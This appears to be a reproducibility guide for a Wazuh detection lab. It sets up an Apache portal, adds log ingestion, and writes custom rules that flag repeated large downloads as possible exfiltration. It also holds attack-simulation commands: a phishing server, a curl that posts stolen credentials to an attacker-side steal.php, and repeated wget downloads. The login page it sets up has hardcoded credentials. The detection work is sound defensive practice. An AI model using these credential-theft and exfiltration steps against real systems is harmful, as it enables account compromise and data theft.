# Configuration Changes & Reproducibility Guide

This document lists every configuration file modified and all commands used to reproduce the lab.

---

## 1️⃣ web01 — Apache Portal Setup

## Install Apache

```bash
sudo apt update
sudo apt install -y apache2
sudo systemctl enable --now apache2
```

## Create Portal Directory

```bash
sudo mkdir -p /var/www/html/portal
```

## Create login.php

**File:**

```
/var/www/html/portal/login.php
```

**Content:**

```php
<?php
if ($_SERVER["REQUEST_METHOD"] === "POST") {
  $u = $_POST["username"] ?? "";
  $p = $_POST["password"] ?? "";
  if ($u === "employee" && $p === "Pass123") {
    echo "Login successful";
  } else {
    echo "Invalid credentials";
  }
}
?>
<form method="POST">
Username: <input name="username"><br>
Password: <input name="password" type="password"><br>
<input type="submit">
</form>
```

## Create 50MB Test File

```bash
sudo fallocate -l 50M /var/www/html/portal/50mbfile.bin
ls -lah /var/www/html/portal/
```

---

# 2️⃣ web01 — Enable Apache Log Monitoring (Wazuh Agent)

**File Edited:**

```
/var/ossec/etc/ossec.conf
```

**Added:**

```xml
<localfile>
  <log_format>apache</log_format>
  <location>/var/log/apache2/access.log</location>
</localfile>
```

## Restart Agent

```bash
sudo systemctl restart wazuh-agent
sudo systemctl status wazuh-agent
```

## Validate Log Ingestion

```bash
sudo grep -i "apache2/access.log" /var/ossec/logs/ossec.log
```

---

# 3️⃣ soc01 — Enable Archives Logging

**File:**

```
/var/ossec/etc/ossec.conf
```

Ensure the following settings are enabled:

```xml
<logall>yes</logall>
<logall_json>yes</logall_json>
```

## Validate Archive Logging

```bash
sudo tail -f /var/ossec/logs/archives/archives.json
```

---

# 4️⃣ soc01 — Custom Detection Rules

**File Created:**

```
/var/ossec/etc/rules/apache_portal_rules.xml
```

**Content:**

```xml
<group name="portal,apache,exfil,">

  <rule id="100910" level="8">
    <if_sid>31108</if_sid>
    <match>/portal/50mbfile.bin</match>
    <description>PORTAL: Large file download observed (/portal/50mbfile.bin)</description>
    <group>portal,apache,exfil,</group>
  </rule>

  <rule id="100913" level="8">
    <if_sid>31511</if_sid>
    <match>/portal/50mbfile.bin</match>
    <description>PORTAL: Large file download observed (wget suppressed -> re-alert)</description>
    <group>portal,apache,exfil,</group>
  </rule>

  <rule id="100911" level="12" frequency="3" timeframe="120">
    <if_matched_sid>100910</if_matched_sid>
    <description>PORTAL: Possible data exfiltration - repeated large downloads (3x in 2m)</description>
  </rule>

</group>
```

## Restart Wazuh Manager

```bash
sudo systemctl restart wazuh-manager
sudo systemctl status wazuh-manager --no-pager
```

---

# 5️⃣ Rule Testing (wazuh-logtest)

```bash
sudo /var/ossec/bin/wazuh-logtest
```

Test with the following sample log:

```
192.168.220.110 - - [17/Feb/2026:00:24:16 +0000] "GET /portal/50mbfile.bin HTTP/1.1" 200 52429109 "-" "Wget/1.25.0"
```

**Expected Result:**

* Rule `100910` triggered
* Alert generated

---

# 6️⃣ Attack Simulation Commands

## Phishing Server (kali)

```bash
php -S 0.0.0.0:8080
```

## Credential Theft Simulation

```bash
curl -i -X POST -d "username=employee&password=Pass123" \
http://192.168.220.110:8080/steal.php
```

## Valid Login (Stolen Credentials)

```bash
curl -A "Mozilla/5.0" -X POST \
-d "username=employee&password=Pass123" \
http://192.168.220.113/portal/login.php
```

## Data Exfiltration

```bash
wget http://192.168.220.113/portal/50mbfile.bin
```

Repeat download with cache bypass:

```bash
wget -O /dev/null "http://192.168.220.113/portal/50mbfile.bin?ts=$(date +%s)"
```

---

# 7️⃣ Alert Verification

## CLI Verification

```bash
sudo tail -f /var/ossec/logs/alerts/alerts.json | grep -E "100910|100913|100911"
```

## Dashboard Verification

Navigate to:

```
Dashboard → Security Events
```

Filter by:

```
rule.id: 100910, 100913, 100911
```

---

# Summary

This lab required modifications to:

* Apache configuration
* Wazuh agent configuration
* Wazuh manager configuration
* Custom rules engine

All changes are documented above for full reproducibility.
